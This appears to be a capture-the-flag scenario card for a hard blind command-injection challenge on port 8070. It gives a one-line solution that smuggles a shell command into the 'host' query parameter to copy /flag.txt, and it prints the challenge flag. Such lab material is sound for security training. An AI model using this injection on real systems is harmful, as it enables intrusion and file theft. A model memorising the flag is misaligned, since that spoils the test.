# Scenario 070 — Blind time-based command injection

**Port:** 8070 · **Difficulty:** hard · **Mode:** black-box · **Vuln:** CMDI-BLIND

`/dns?host=x;cat /flag.txt > /tmp/r;#` then `/peek`.

## Flag
`FLAG{4edfa454627c28467979d92e68e1bd8f}`
